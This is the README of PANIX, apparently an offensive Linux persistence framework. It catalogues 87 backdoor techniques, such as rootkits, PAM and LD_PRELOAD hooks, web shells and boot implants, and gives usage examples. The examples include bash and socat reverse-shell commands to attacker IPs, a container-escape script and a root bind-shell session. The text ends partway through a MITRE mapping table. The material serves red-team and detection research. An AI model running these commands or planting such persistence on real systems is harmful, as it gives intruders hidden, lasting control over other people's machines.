<p align="center">
  <img src="https://github.com/user-attachments/assets/92536790-efb0-44c0-8d53-fc8b0d1e8683" alt="PANIX logo"width="1010" height="750"> 
  <h1 align="center"><a href="https://github.com/Aegrah/PANIX/">PANIX - Persistence Against *NIX</a></h1>
</p>

![](https://i.imgur.com/waxVImv.png)

PANIX is a powerful, modular, and highly customizable Linux persistence framework designed for security researchers, detection engineers, penetration testers, CTF enthusiasts, and more. Built with versatility in mind, PANIX emphasizes functionality, making it an essential tool for understanding and implementing a wide range of persistence techniques.

![](https://i.imgur.com/waxVImv.png)

# Features
PANIX provides 87 techniques for simulating and researching Linux persistence mechanisms.

| **Feature** | **Description** | **Root** | **User** |
|-------------|-----------------|:--------:|:--------:|
| **ACPI Event Handler** | Executes from ACPI hardware events. | ✅ | ❌ |
| **adduser.local Hook** | Executes when a user is created on Debian/Ubuntu. | ✅ | ❌ |
| **Alternatives** | Hijacks the `update-alternatives` mechanism. | ✅ | ❌ |
| **At Job Persistence** | Adds a command to an `at` job. | ✅ | ✅ |
| **Auditd Plugin** | Executes from audit events through an auditd plugin. | ✅ | ❌ |
| **Authorized Keys** | Adds a public key to `authorized_keys` for SSH access. | ✅ | ✅ |
| **Auto-Completion Hijack** | Executes when shell tab completion is invoked. | ✅ | ❌ |
| **BASH_ENV Injection** | Executes from non-interactive Bash scripts through `BASH_ENV`. | ✅ | ❌ |
| **Backdoor System User** | Backdoors a system user for SSH access. | ✅ | ❌ |
| **Backdoor User** | Creates a backdoor user with `UID=0`. | ✅ | ❌ |
| **Bash Completion Hook** | Executes whenever a new Bash shell loads completion hooks. | ✅ | ❌ |
| **Bind Shell** | Runs a precompiled or LOLBin-based bind shell. | ✅ | ✅ |
| **CA Certificate Hook** | Executes from CA certificate update hooks. | ✅ | ❌ |
| **Capabilities Backdoor** | Adds Linux capabilities to a binary. | ✅ | ❌ |
| **Core Pattern Handler** | Pipes core dumps to a command through `kernel.core_pattern`. | ✅ | ❌ |
| **Create User** | Creates a new user account. | ✅ | ❌ |
| **Cron Job Persistence** | Adds a persistent cron job. | ✅ | ✅ |
| **CUPS Backend/Filter** | Executes when a CUPS print job runs. | ✅ | ❌ |
| **D-Bus Backdoor** | Hijacks a system or session D-Bus service. | ✅ | ✅ |
| **DHCP Client Hook** | Executes when DHCP lease events occur. | ✅ | ❌ |
| **Diamorphine Rootkit** | Installs the Diamorphine loadable kernel module rootkit. | ✅ | ❌ |
| **DPKG/APT Hooks** | Executes after package-manager operations. | ✅ | ❌ |
| **eBPF Magic Packet Backdoor** | Uses eBPF traffic control as a kernel-level network trigger. | ✅ | ❌ |
| **Fail2Ban Action** | Executes from a Fail2Ban action. | ✅ | ❌ |
| **fstab Mount Helper** | Executes a mount helper during boot-time mounts. | ✅ | ❌ |
| **GDB Startup** | Executes through a targeted `.gdbinit` file. | ✅ | ✅ |
| **Generator Persistence** | Uses a systemd generator to create persistent units. | ✅ | ❌ |
| **Git Persistence** | Uses Git hooks or pagers inside Git repositories. | ✅ | ✅ |
| **glibc-hwcaps Hijacking** | Hijacks shared-library resolution through `glibc-hwcaps`. | ✅ | ❌ |
| **Graphical Session** | Hooks GDM, LightDM, SDDM, Xsession, or Wayland session startup. | ✅ | ✅ |
| **GRUB Backdoor** | Modifies GRUB to execute a payload at boot. | ✅ | ❌ |
| **ifupdown Hook** | Executes through an `if-up.d` network hook. | ✅ | ❌ |
| **inetd/xinetd Service** | Registers a per-connection handler with an internet super-server. | ✅ | ❌ |
| **Initramfs Persistence** | Injects a backdoor into initramfs for execution on reboot. | ✅ | ❌ |
| **INPUTRC Key Binding** | Executes from a Readline key binding. | ✅ | ❌ |
| **Kernel Install Hook** | Executes when the kernel is installed or updated. | ✅ | ❌ |
| **LD_AUDIT Backdoor** | Uses `LD_AUDIT` for library injection and file hiding. | ✅ | ❌ |
| **LD_PRELOAD Backdoor** | Uses `LD_PRELOAD` to inject a malicious library. | ✅ | ❌ |
| **Less Pager** | Executes through `lessfilter` or `lesspipe`. | ✅ | ✅ |
| **LKM Backdoor** | Loads a malicious kernel module. | ✅ | ❌ |
| **Logrotate Hook** | Executes from a logrotate `postrotate` action. | ✅ | ❌ |
| **Mail Hooks** | Uses aliases, forwarding, content filters, or `procmailrc`. | ✅ | ✅ |
| **Malicious Container** | Deploys a Docker container with a host-escape path. | ✅ | ✅ |
| **Malicious Package** | Installs a malicious DPKG or RPM package. | ✅ | ❌ |
| **modprobe Install Hook** | Executes when a targeted kernel module is loaded. | ✅ | ❌ |
| **kernel.modprobe Hijack** | Replaces the `kernel.modprobe` helper used for module autoloading. | ✅ | ❌ |
| **MOTD Backdoor** | Executes through Message of the Day scripts. | ✅ | ❌ |
| **needrestart Hook** | Executes Perl from a `needrestart` configuration hook. | ✅ | ❌ |
| **NetworkManager Hook** | Uses a NetworkManager dispatcher script. | ✅ | ❌ |
| **NSS Module** | Loads a malicious NSS module into identity-aware processes. | ✅ | ❌ |
| **Package Manager Hooks** | Hooks APT, YUM, or DNF operations. | ✅ | ❌ |
| **PAM Persistence** | Uses a rogue PAM module or `pam_exec`. | ✅ | ❌ |
| **Backdoored /etc/passwd** | Adds a malicious user directly to `/etc/passwd`. | ✅ | ❌ |
| **Password Change** | Changes a user password to retain account access. | ✅ | ❌ |
| **Polkit Backdoor** | Creates an overly permissive Polkit rule. | ✅ | ❌ |
| **Python Startup Hooks** | Uses `.pth`, `sitecustomize`, or `usercustomize` startup hooks. | ✅ | ✅ |
| **Backdoored /etc/rc.local** | Executes from `/etc/rc.local`. | ✅ | ❌ |
| **Reverse Shell** | Establishes a reverse shell using multiple supported LOLBins. | ✅ | ✅ |
| **rsyslog omprog** | Executes from log events through the `omprog` module. | ✅ | ❌ |
| **Shadow SUID** | Uses `binfmt_misc` to create SUID-like execution hidden from standard SUID searches. | ✅ | ❌ |
| **Share/Mount Persistence** | Uses fstab, NFS, or Samba mount configuration. | ✅ | ❌ |
| **Shell Profile Persistence** | Modifies shell profiles to execute at login or shell startup. | ✅ | ✅ |
| **/etc/skel Poisoning** | Plants files that are copied into newly created user homes. | ✅ | ✅ |
| **SNMP Extend** | Registers a remotely triggered SNMP extension. | ✅ | ❌ |
| **SSH Client Configuration** | Executes through SSH client `Match exec` configuration. | ✅ | ✅ |
| **SSH Key Persistence** | Adds or manipulates SSH keys. | ✅ | ✅ |
| **SSHD AuthorizedKeysCommand** | Proxies SSH key lookup through `AuthorizedKeysCommand`. | ✅ | ❌ |
| **SSH RC** | Executes commands when an SSH session starts. | ✅ | ✅ |
| **Sudo Audit Plugin** | Registers a malicious sudo audit plugin. | ✅ | ❌ |
| **Sudoers Backdoor** | Grants elevated privileges through sudoers configuration. | ✅ | ❌ |
| **SUID Backdoor** | Sets the SUID bit on a backdoored binary. | ✅ | ❌ |
| **System Binary Backdoor** | Wraps or replaces a system binary. | ✅ | ❌ |
| **systemd Sleep Hook** | Executes on system suspend or resume. | ✅ | ❌ |
| **Systemd Service** | Creates a persistent systemd service or timer. | ✅ | ✅ |
| **Systemd Drop-In** | Overrides a systemd unit through a `.conf` drop-in. | ✅ | ✅ |
| **Systemd Path Unit** | Executes when a monitored filesystem path changes. | ✅ | ❌ |
| **Systemd Shutdown Hook** | Executes during shutdown or reboot. | ✅ | ❌ |
| **Systemd Socket** | Uses socket activation for a zero-process listener. | ✅ | ❌ |
| **Backdoored /etc/init.d** | Establishes persistence through a SysV init script. | ✅ | ❌ |
| **TCP Wrappers** | Spawns a command from `/etc/hosts.allow` on a connection. | ✅ | ❌ |
| **tmux/screen Configuration** | Executes when a tmux or screen session starts. | ✅ | ✅ |
| **tmpfiles.d** | Uses tmpfiles configuration to restore a persistent payload. | ✅ | ❌ |
| **Udev Persistence** | Executes from a udev hardware-event rule. | ✅ | ❌ |
| **Systemd User Environment Generator** | Executes when a systemd user session environment is generated. | ✅ | ❌ |
| **Vim Plugin** | Executes whenever Vim or Vi starts. | ✅ | ✅ |
| **Web Shell Persistence** | Deploys a PHP or Python web shell. | ✅ | ✅ |
| **XDG Autostart** | Executes from an XDG autostart entry at graphical login. | ✅ | ✅ |

![](https://i.imgur.com/waxVImv.png)

# Support
PANIX offers comprehensive support across various Linux distributions.

| **Distribution** | **Support** | **Tested Version**                                             |
|------------------|-----------|------------------------------------------------------------------|
| **Debian**       | ✅       | Debian 11 & 12                                                   |
| **Ubuntu**       | ✅       | Ubuntu 22.04 (Diamorphine unavailable)                           |
| **RHEL**         | ✅       | RHEL 9 (MOTD & Pre-OS Boot techniques unavailable)               |
| **CentOS**       | ✅       | CentOS Stream 9 & 7 (MOTD & Pre-OS Boot techniques unavailable)  |
| **Fedora**       | ✅       | Not fully tested                                                 |
| **Arch Linux**   | ✅       | Not fully tested                                                 |
| **OpenSUSE**     | ✅       | Not fully tested                                                 |

Custom or outdated Linux distributions may have different configurations or lack specific features, causing mechanisms to fail on untested versions. If a default command fails, use the `--custom` flag available in most features to adjust paths and commands for your environment. Review and modify the script to suit your needs if that doesn't resolve the issue.

**Contributions via pull requests or issues for new features, updates, or ideas are always welcome!**

![](https://i.imgur.com/waxVImv.png)

# Repository Structure
The PANIX repository is designed for modularity, maintainability, and ease of extension. Each persistence mechanism includes setup and revert scripts, simplifying management, and removal.

```plaintext
PANIX/
├── main.sh           # Core logic and argument parsing.
├── modules/          # Persistence mechanism scripts.
│   ├── common.sh     # Shared functions.
│   ├── setup_*.sh    # Setup scripts.
│   └── revert/       # Revert scripts.
├── build.sh          # Builds the distributable script.
├── panix.sh          # Final distributable script.
└── README.md         # Documentation.
```

## Key Benefits
- **Paired Setup & Revert**: Every `setup_*.sh` has a corresponding `revert_*.sh`, ensuring easy removal of persistence mechanisms.
- **Modular Design**: Easily modify existing modules or add new ones without affecting the core script.
- **Simple Expansion**: To add new functionality:
  1. Create a new `setup_*.sh` in `modules/`.
  2. Add a corresponding `revert_*.sh` in `modules/revert/`.
  3. Update `main.sh` to include the new scripts.
  4. Update `common.sh` to include the module in the help menu.
  4. Run `build.sh` to generate the updated `panix.sh`.

![](https://i.imgur.com/waxVImv.png)

# Getting Started
Getting PANIX up and running is as simple as downloading the script from the [release page](https://github.com/Aegrah/PANIX/releases/tag/panix-v3.0.0) and executing it:
```
curl -sL https://github.com/Aegrah/PANIX/releases/download/panix-v3.0.0/panix.sh | bash
```
Or download it and execute it manually:
```
# Download through curl or wget
curl -sL https://github.com/Aegrah/PANIX/releases/download/panix-v3.0.0/panix.sh -o panix.sh
wget https://github.com/Aegrah/PANIX/releases/download/panix-v3.0.0/panix.sh -O panix.sh

# Grant execution permissions and execute the script.
chmod +x panix.sh
./panix.sh
```

Executing the script will either show the `root` or `user` help menu, depending on the privileges the current user has.

```
panix@panix-demo:~$ sudo ./panix.sh
 __
|__)  /\  |\ | | \_/
|    /~~\ | \| | / \

@RFGroenewoud

Root User Options:

  --at                   At job persistence
  --acpi                 ACPI event handler persistence (hardware event trigger)
  --adduser-hook         adduser.local hook persistence (fires on user creation, Debian/Ubuntu)
  --audit                auditd plugin persistence (audit-event triggered execution)
  --authorized-keys      Add public key to authorized keys
  --alternatives         Alternatives (update-alternatives) persistence
  --auto-completion      Auto-completion hijack persistence (fires on tab-completion)
  --bash-completion      Bash completion hook persistence (fires on every new shell)
  --bash-env             BASH_ENV injection persistence (fires on non-interactive bash scripts)
  --backdoor-user        Create backdoor user
  --backdoor-system-user Create backdoor system user
  --bind-shell           Execute backgrounded bind shell (supports multiple LOLBins)
  --ca-cert              CA certificate update hook persistence (sleeper technique)
  --cap                  Add capabilities persistence
  --core-pattern         kernel.core_pattern pipe handler persistence (crash-triggered)
  --create-user          Create a new user
  --cron                 Cron job persistence
  --cups                 CUPS backend/filter persistence (print job trigger)
  --dbus                 D-Bus persistence (system bus / session bus hijacking)
  --dhcp                 DHCP client hook persistence (dhclient/dhcpcd lease-event trigger)
  --dpkg-hooks           dpkg/APT post-invoke hook persistence (package operation trigger)
  --ebpf                 eBPF magic packet backdoor (tc LOLBin, kernel-level trigger)
  --fail2ban             fail2ban action persistence (attack-triggered, self-sustaining)
  --fstab                fstab mount helper persistence (boot-time execution)
  --generator            Generator persistence
  --git                  Git hook/pager persistence
  --gdb                  GDB .gdbinit persistence (developer-targeted, fires on gdb use)
  --grub                 GRUB bootloader persistence
  --hwcaps               glibc-hwcaps shared library hijacking (no LD_PRELOAD, no config)
  --ifupdown             ifupdown if-up.d hook script persistence
  --initd                SysV Init (init.d) persistence
  --kernel-hook          Kernel install hook persistence (fires on kernel updates)
  --inputrc              Readline INPUTRC key binding persistence (keystroke-triggered)
  --initramfs            Initramfs persistence
  --inetd                inetd/xinetd super-server persistence (legacy, per-connection handler)
  --ld-audit             LD_AUDIT file-hiding rootkit (educational technique showcase)
  --ld-preload           LD_PRELOAD backdoor persistence
  --less                 Less pager persistence (lessfilter/lesspipe)
  --lkm                  Loadable Kernel Module (LKM) persistence
  --logrotate            Logrotate postrotate persistence
  --mail                 Mail persistence (alias/forward/content-filter/procmailrc)
  --modprobe             modprobe.d install hook persistence (kernel module load trigger)
  --modprobe-sysctl      kernel.modprobe sysctl hijack persistence (module auto-load trigger)
  --malicious-container  Docker container with host escape
  --malicious-package    Build and Install a package for persistence (DPKG/RPM)
  --motd                 Message Of The Day (MOTD) persistence (not available on RHEL derivatives)
  --needrestart          needrestart conf.d hook persistence (apt-operation triggered, Perl eval)
  --network-manager      NetworkManager dispatcher script persistence
  --nss                  NSS module persistence (dlopen'd into sudo, su, sshd, id, etc.)
  --package-manager      Package Manager persistence (APT/YUM/DNF)
  --pam                  Pluggable Authentication Module (PAM) persistence (backdoored PAM & pam_exec)
  --passwd-user          Add user to /etc/passwd directly
  --password-change      Change user password
  --polkit               Allow pkexec as any user through Polkit
  --python-pth           Python .pth file persistence (pth/sitecustomize/usercustomize)
  --rc-local             Run Control (rc.local) persistence
  --reverse-shell        Reverse shell persistence (supports multiple LOLBins)
  --rsyslog              rsyslog omprog persistence (log-event triggered execution)
  --rootkit              Diamorphine (LKM) rootkit persistence
  --shadow-suid          Shadow SUID persistence (binfmt_misc, invisible to find -perm)
  --share                Share/mount persistence (fstab/nfs/samba)
  --shell-profile        Shell profile persistence
  --skel                 /etc/skel/ poisoning (forward-looking, new user persistence)
  --snmp                 SNMP extend persistence (remote network trigger, zero process)
  --ssh-key              SSH key persistence
  --ssh-config           SSH client config persistence (Match exec, lateral-movement trigger)
  --sshd-opts            SSHD AuthorizedKeysCommand proxy persistence
  --sshrc                SSH session run commands persistence (root/user)
  --sudo-plugin          Sudo audit plugin persistence
  --sudoers              Sudoers persistence
  --suid                 SUID persistence
  --system-binary        System binary persistence
  --system-sleep         systemd system-sleep hook persistence (suspend/resume trigger)
  --systemd              Systemd service persistence
  --systemd-dropin       Systemd .conf drop-in override persistence
  --systemd-path         systemd .path unit persistence (filesystem-event trigger)
  --systemd-shutdown     systemd system-shutdown hook persistence (shutdown/reboot trigger)
  --systemd-socket       systemd socket activation persistence (zero-process bind shell)
  --tcp-wrappers         TCP wrappers spawn persistence (/etc/hosts.allow connection trigger)
  --tmux                 tmux/screen config persistence (fires on session start)
  --tmpfiles             Tmpfiles.d persistence enabler (self-healing profile.d payload)
  --udev                 Udev (driver) persistence
  --user-env-generator   systemd user-environment-generator persistence (user session trigger)
  --vim-plugin           Vim plugin persistence (fires on every vim/vi open)
  --web-shell            Web shell persistence (PHP/Python)
  --xdg                  XDG autostart persistence
  --graphical-session    Graphical session persistence (GDM/LightDM/SDDM/Xsession.d/Wayland)
  --revert               Revert most changes made by PANIX' default options
  --mitre-matrix         Display the MITRE ATT&CK Matrix for PANIX
  --quiet (-q)           Quiet mode (no banner)
```

![](https://i.imgur.com/waxVImv.png)

# Examples
The script should be largely self-explanatory, however, this section will show a few examples of how to work with PANIX.

## Help Menu
Every persistence mechanism has a separate help menu:

```
ruben@ubuntu2204:~$ sudo ./panix.sh --udev --help
Usage: ./panix.sh --udev [OPTIONS]
--examples                              Display command examples
-default                               Use default udev settings
  --ip <ip>                               Specify IP address
  --port <port>                           Specify port number
  --sedexp | --at | --cron | --systemd    Specify the mechanism to use
--custom                                Use custom udev settings
  --command <command>                     Specify custom command
  --path <path>                           Specify custom path
--help|-h                               Show this help message
```

Every persistence mechanism also has an `--examples` flag that shows default and custom examples, aiding in crafting the command that works for you.

```
ruben@ubuntu2204:~$ ./panix.sh --git --examples
Examples:
--default:
./panix.sh --git --default --ip 10.10.10.10 --port 1337 --hook|--pager

--custom:
./panix.sh --git --custom --command "(nohup setsid /bin/bash -c 'bash -i >& /dev/tcp/10.10.10.10/1337 0>&1' > /dev/null 2>&1 &) &" --path "gitdir/.git/hooks/pre-commit" --hook

./panix.sh --git --custom --command "nohup setsid /bin/bash -c 'bash -i >& /dev/tcp/10.10.10.10/1337 0>&1' > /dev/null 2>&1 & ${PAGER:-less}" --path "~/.gitconfig --pager"
```

## Execution
Most of the persistence mechanisms are very simple, and will (hopefully) not require much explanation. For example, systemd persistence can be set up simply through executing:

```
ruben@ubuntu2204:~$ sudo ./panix.sh --systemd --default --ip 10.10.10.10 --port 1337
Service file created successfully!
Timer file created successfully!
Created symlink /etc/systemd/system/timers.target.wants/dbus-org.freedesktop.resolved.timer → /usr/local/lib/systemd/system/dbus-org.freedesktop.resolved.timer.
[+] Systemd service persistence established!
```
When setting up a persistence mechanism, the script will let you know whether it worked, and in cases where information is needed to work with the persistence mechanism, additional information is provided. For example the bind shell mechanism:
```
ruben@ubuntu2204:~$ sudo ./panix.sh --bind-shell --default --architecture x64
[+] Bind shell binary /tmp/bd64 created and executed in the background.
[+] The bind shell is listening on port 9001.
[+] To interact with it from a different system, use: nc -nv <IP> 9001
[+] Bind shell persistence established!
```
Allowing you to interact with the bind shell:
```
❯ nc -nv 192.168.211.130 9001
(UNKNOWN) [192.168.211.130] 9001 (?) open
whoami
root
```
The same goes for mechanisms that have additional built-in features such as the Docker persistence mechanism, with a built-in root host escape:
```
ruben@ubuntu2204:~$ sudo ./panix.sh --malicious-container --ip 192.168.211.131 --port 330
[+] Building 10.4s (9/9) FINISHED                                                                                                                                            docker:default
 => [internal] load build definition from Dockerfile                                                                                                                                   0.0s
 => => transferring dockerfile: 722B                                                                                                                                                   0.0s
 => [internal] load metadata for docker.io/library/alpine:latest                                                                                                                       2.1s
 => [internal] load .dockerignore                                                                                                                                                      0.0s
 => => transferring context: 2B                                                                                                                                                        0.0s
 => [1/5] FROM docker.io/library/alpine:latest@sha256:b89d9c93e9ed3597455c90a0b88a8bbb5cb7188438f70953fede212a0c4394e0                                                                 0.8s
 => => resolve docker.io/library/alpine:latest@sha256:b89d9c93e9ed3597455c90a0b88a8bbb5cb7188438f70953fede212a0c4394e0                                                                 0.0s
 => => sha256:b89d9c93e9ed3597455c90a0b88a8bbb5cb7188438f70953fede212a0c4394e0 1.85kB / 1.85kB                                                                                         0.0s
 => => sha256:dabf91b69c191a1a0a1628fd6bdd029c0c4018041c7f052870bb13c5a222ae76 528B / 528B                                                                                             0.0s
 => => sha256:a606584aa9aa875552092ec9e1d62cb98d486f51f389609914039aabd9414687 1.47kB / 1.47kB                                                                                         0.0s
 => => sha256:ec99f8b99825a742d50fb3ce173d291378a46ab54b8ef7dd75e5654e2a296e99 3.62MB / 3.62MB                                                                                         0.4s
 => => extracting sha256:ec99f8b99825a742d50fb3ce173d291378a46ab54b8ef7dd75e5654e2a296e99                                                                                              0.2s
 => [2/5] RUN apk add --no-cache bash socat sudo util-linux procps                                                                                                                     4.4s
 => [3/5] RUN adduser -D lowprivuser                                                                                                                                                   0.6s
 => [4/5] RUN echo '#!/bin/bash' > /usr/local/bin/entrypoint.sh && echo 'while true; do /bin/bash -c "socat exec:\"/bin/bash\",pty,stderr,setsid,sigint,sane tcp:192.168.211.131:330"  0.8s
 => [5/5] RUN echo '#!/bin/bash' > /usr/local/bin/escape.sh && echo 'sudo nsenter -t 1 -m -u -i -n -p -- su -' >> /usr/local/bin/escape.sh && chmod +x /usr/local/bin/escape.sh && ec  0.8s
 => exporting to image                                                                                                                                                                 0.6s
 => => exporting layers                                                                                                                                                                0.6s
 => => writing image sha256:b36eb0d13ee1a0c57c3e6a1ee0255ef474986f44d65b177c539b2ffb1d248790                                                                                           0.0s
 => => naming to docker.io/library/malicious-container                                                                                                                                 0.0s
86ce6b00e872bb8c21d0dae21e747e830bb70b44ab7946558e563bf7f4b626ef
[+] Persistence through malicious Docker container complete.
[+] To escape the container with root privileges, run '/usr/local/bin/escape.sh'.
```
Which shows you exactly how to escape the container, and get access to the host.
```
❯ nc -nvlp 330
listening on [any] 330 ...
connect to [192.168.211.131] from (UNKNOWN) [192.168.211.130] 43400
86ce6b00e872:/$ /usr/local/bin/escape.sh
/usr/local/bin/escape.sh
root@ubuntu2204:~#
```

## Revert Mechanism
PANIX can clean its mess through the `--revert` command. Both for seperate modules:

```
ruben@ubuntu2204:~$ sudo ./panix.sh --revert rootkit

######################### [+] Reverting rootkit module... ######################### 

[+] Sending 'kill -63 0' to unload the rootkit module... 
[+] Signal sent successfully.
[+] Identifying loaded rootkit kernel modules in /dev/shm/.rk...
[+] Unloading rootkit rkit... 
[+] Kernel module 'rkit' unloaded successfully.
[+] Rootkit rkit unloaded successfully.
[+] Removing kernel module files from /dev/shm/.rk...
[+] Removed file: /dev/shm/.rk/restore_rkit.ko
[+] Removed directory: /dev/shm/.rk
[+] Removing downloaded files in /tmp...
[-] Directory not found: /tmp/diamorphine
[-] File not found: /tmp/diamorphine.zip
[+] Removed file: /tmp/diamorphine.tar
[-] Directory not found: /tmp/Diamorphine.git
[+] Reloading kernel modules...
[+] Kernel modules reloaded successfully.
```

And for all modules:
```
ruben@ubuntu2204:~$ sudo ./panix.sh --revert all

[+] Running full reversion with --revert-all...
[+] Reverting all modules...

######################### [+] Reverting revert_at... #########################

Error: 'at' binary is not present. Cannot revert 'at' jobs.
[-] Failed to revert revert_at. Exit Code: 1

######################### [+] Reverting revert_authorized_keys... #########################

[-] Backup file /root/.ssh/authorized_keys.bak not found. No changes made.
[+] revert_authorized_keys reverted successfully.

######################### [+] Reverting revert_backdoor_user... #########################

[+] No backdoor users found.
[+] revert_backdoor_user reverted successfully.

######################### [+] Reverting revert_bind_shell... #########################

[+] Searching for bind shell processes and killing them if present...
[+] revert_bind_shell reverted successfully.

[...]

[+] Reversion of all modules complete.
```

## MITRE ATT&CK Matrix
PANIX has a built-in MITRE ATT&CK matrix that displays the techniques and sub-techniques available. 

```
ruben@ubuntu2204:~$ ./panix.sh --mitre-matrix

MITRE ATT&CK Matrix - Persistence Techniques Supported by PANIX

Persistence Method        Technique Name                           Technique ID    Sub-technique Name                       Sub-technique ID     URL                                                                   
-------------------       --------------                           -------------   -----------------                        ---------------      ---------------------------------------------                         
--at                      Scheduled Task                           T1053           At                                       T1053.002            https://attack.mitre.org/techniques/T1053/002
--acpi                    Event Triggered Execution                T1546           N/A                                      N/A                  https://attack.mitre.org/techniques/T1546
--adduser-hook            Event Triggered Execution                T1546           N/A                                      N/A                  https://attack.mitre.org/techniques/T1546
--audit                   Event Triggered Execution                T1546           N/A                                      N/A                  https://attack.mitre.org/techniques/T1546
--authorized-keys         Account Manipulation                     T1098           SSH Authorized Keys                      T1098.004            https://attack.mitre.org/techniques/T1098/004
--backdoor-user           Create Account                           T1136           Local Account                            T1136.001            https://attack.mitre.org/techniques/T1136/001
--backdoor-system-user    Account Manipulation                     T1098           SSH Authorized Keys                      T1098.004            https://attack.mitre.org/techniques/T1098/004
--alternatives            Event Triggered Execution                T1546           N/A                                      N/A                  https://attack.mitre.org/techniques/T1546
--auto-completion         Event Triggered Execution                T1546           Unix Shell Configuration Modification    T1546.004            https://attack.mitre.org/techniques/T1546/004
--bash-completion         Event Triggered Execution                T1546           Unix Shell Configuration Modification    T1546.004            https://attack.mitre.org/techniques/T1546/004
--bash-env                Event Triggered Execution                T1546           Unix Shell Configuration Modification    T1546.004            https://attack.mitre.org/techniques/T1546/004
--bind-shell              Command and Scripting Interpreter        T1059           Unix Shell                               T1059.004            https://attack.mitre.org/techniques/T1059/004
--ca-cert                 Event Triggered Execution                T1546           N/A                                      N/A                  https://attack.mitre.org/techniques/T1546
--cap                     Abuse Elevation Control Mechanism        T1548           N/A                                      N/A                  https://attack.mitre.org/techniques/T1548
--core-pattern            Event Triggered Execution                T1546           N/A                                      N/A                  https://attack.mitre.org/techniques/T1546
--create-user             Create Account                           T1136           Local Account                            T1136.001            https://attack.mitre.org/techniques/T1136/001
--cron                    Scheduled Task                           T1053           Cron                                     T1053.003            https://attack.mitre.org/techniques/T1053/003
--cups                    Event Triggered Execution                T1546           N/A                                      N/A                  https://attack.mitre.org/techniques/T1546
--dbus                    Create or Modify System Process          T1543           N/A                                      N/A                  https://attack.mitre.org/techniques/T1543
--dhcp                    Event Triggered Execution                T1546           N/A                                      N/A                  https://attack.mitre.org/techniques/T1546
--dpkg-hooks              Event Triggered Execution                T1546           Installer Packages                       T1546.016            https://attack.mitre.org/techniques/T1546/016
--ebpf                    Traffic Signaling                        T1205           Socket Filters                           T1205.002            https://attack.mitre.org/techniques/T1205/002
--fail2ban                Event Triggered Execution                T1546           N/A                                      N/A                  https://attack.mitre.org/techniques/T1546
--fstab                   Boot or Logon Initialization Scripts     T1037           N/A                                      N/A                  https://attack.mitre.org/techniques/T1037
--generator               Create or Modify System Process          T1543           Systemd Service                          T1543.002            https://attack.mitre.org/techniques/T1543/002
--gdb                     Event Triggered Execution                T1546           N/A                                      N/A                  https://attack.mitre.org/techniques/T1546
--git                     Event Triggered Execution                T1546           N/A                                      N/A                  https://attack.mitre.org/techniques/T1546
--graphical-session       Boot or Logon Initialization Scripts     T1037           N/A                                      N/A                  https://attack.mitre.org/techniques/T1037
--grub                    Pre-OS Boot                              T1542           Bootkit                                  T1542.003            https://attack.mitre.org/techniques/T1542/003
--hwcaps                  Hijack Execution Flow                    T1574           Dynamic Linker Hijacking                 T1574.006            https://attack.mitre.org/techniques/T1574/006
--ifupdown                Event Triggered Execution                T1546           N/A                                      N/A                  https://attack.mitre.org/techniques/T1546
--initd                   Boot or Logon Initialization Scripts     T1037           RC Scripts                               T1037.004            https://attack.mitre.org/techniques/T1037/004
--inputrc                 Event Triggered Execution                T1546           Unix Shell Configuration Modification    T1546.004            https://attack.mitre.org/techniques/T1546/004
--initramfs               Pre-OS Boot                              T1542           Bootkit                                  T1542.003            https://attack.mitre.org/techniques/T1542/003
--inetd                   Create or Modify System Process          T1543           N/A                                      N/A                  https://attack.mitre.org/techniques/T1543
--kernel-hook             Event Triggered Execution                T1546           N/A                                      N/A                  https://attack.mitre.org/techniques/T1546
--ld-audit                Hijack Execution Flow                    T1574           Dynamic Linker Hijacking                 T1574.006            https://attack.mitre.org/techniques/T1574/006
--ld-preload              Hijack Execution Flow                    T1574           Dynamic Linker Hijacking                 T1574.006            https://attack.mitre.org/techniques/T1574/006
--less                    Event Triggered Execution                T1546           N/A                                      N/A                  https://attack.mitre.org/techniques/T1546
--lkm                     Boot or Logon Autostart Execution        T1547           Kernel Modules and Extensions            T1547.006            https://attack.mitre.org/techniques/T1547/006
--logrotate               Event Triggered Execution                T1546           N/A                                      N/A                  https://attack.mitre.org/techniques/T1546
--malicious-container     Deploy Container                         T1610           N/A                                      N/A                  https://attack.mitre.org/techniques/T1610
--mail                    Event Triggered Execution                T1546           N/A                                      N/A                  https://attack.mitre.org/techniques/T1546
--modprobe                Event Triggered Execution                T1546           N/A                                      N/A                  https://attack.mitre.org/techniques/T1546
--modprobe-sysctl         Event Triggered Execution                T1546           N/A                                      N/A                  https://attack.mitre.org/techniques/T1546
--malicious-package       Event Triggered Execution                T1546           Installer Packages                       T1546.016            https://attack.mitre.org/techniques/T1546/016
--motd                    Boot or Logon Initialization Scripts     T1037           N/A                                      N/A                  https://attack.mitre.org/techniques/T1037
--needrestart             Event Triggered Execution                T1546           N/A                                      N/A                  https://attack.mitre.org/techniques/T1546
--network-manager         Event Triggered Execution                T1546           N/A                                      N/A                  https://attack.mitre.org/techniques/T1546
--nss                     Event Triggered Execution                T1546           N/A                                      N/A                  https://attack.mitre.org/techniques/T1546
--package-manager         Event Triggered Execution                T1546           Installer Packages                       T1546.016            https://attack.mitre.org/techniques/T1546/016
--pam                     Modify Authentication Process            T1556           Pluggable Authentication Modules         T1556.003            https://attack.mitre.org/techniques/T1556/003
--passwd-user             Account Manipulation                     T1098           N/A                                      N/A                  https://attack.mitre.org/techniques/T1098
--password-change         Account Manipulation                     T1098           N/A                                      N/A                  https://attack.mitre.org/techniques/T1098
--polkit                  Abuse Elevation Control Mechanism        T1548           N/A                                      N/A                  https://attack.mitre.org/techniques/T1548
--python-pth              Event Triggered Execution                T1546           Python Startup Hooks                     T1546.018            https://attack.mitre.org/techniques/T1546/018
--rc-local                Boot or Logon Initialization Scripts     T1037           RC Scripts                               T1037.004            https://attack.mitre.org/techniques/T1037/004
--reverse-shell           Command and Scripting Interpreter        T1059           Unix Shell                               T1059.004            https://attack.mitre.org/techniques/T1059/004
--rootkit                 Rootkit                                  T1014           N/A                                      N/A                  https://attack.mitre.org/techniques/T1014
--rsyslog                 Event Triggered Execution                T1546           N/A                                      N/A                  https://attack.mitre.org/techniques/T1546
--shadow-suid             Abuse Elevation Control Mechanism        T1548           Setuid and Setgid                        T1548.001            https://attack.mitre.org/techniques/T1548/001
--share                   Boot or Logon Initialization Scripts     T1037           N/A                                      N/A                  https://attack.mitre.org/techniques/T1037
--shell-profile           Event Triggered Execution                T1546           Unix Shell Configuration Modification    T1546.004            https://attack.mitre.org/techniques/T1546/004
--skel                    Event Triggered Execution                T1546           Unix Shell Configuration Modification    T1546.004            https://attack.mitre.org/techniques/T1546/004
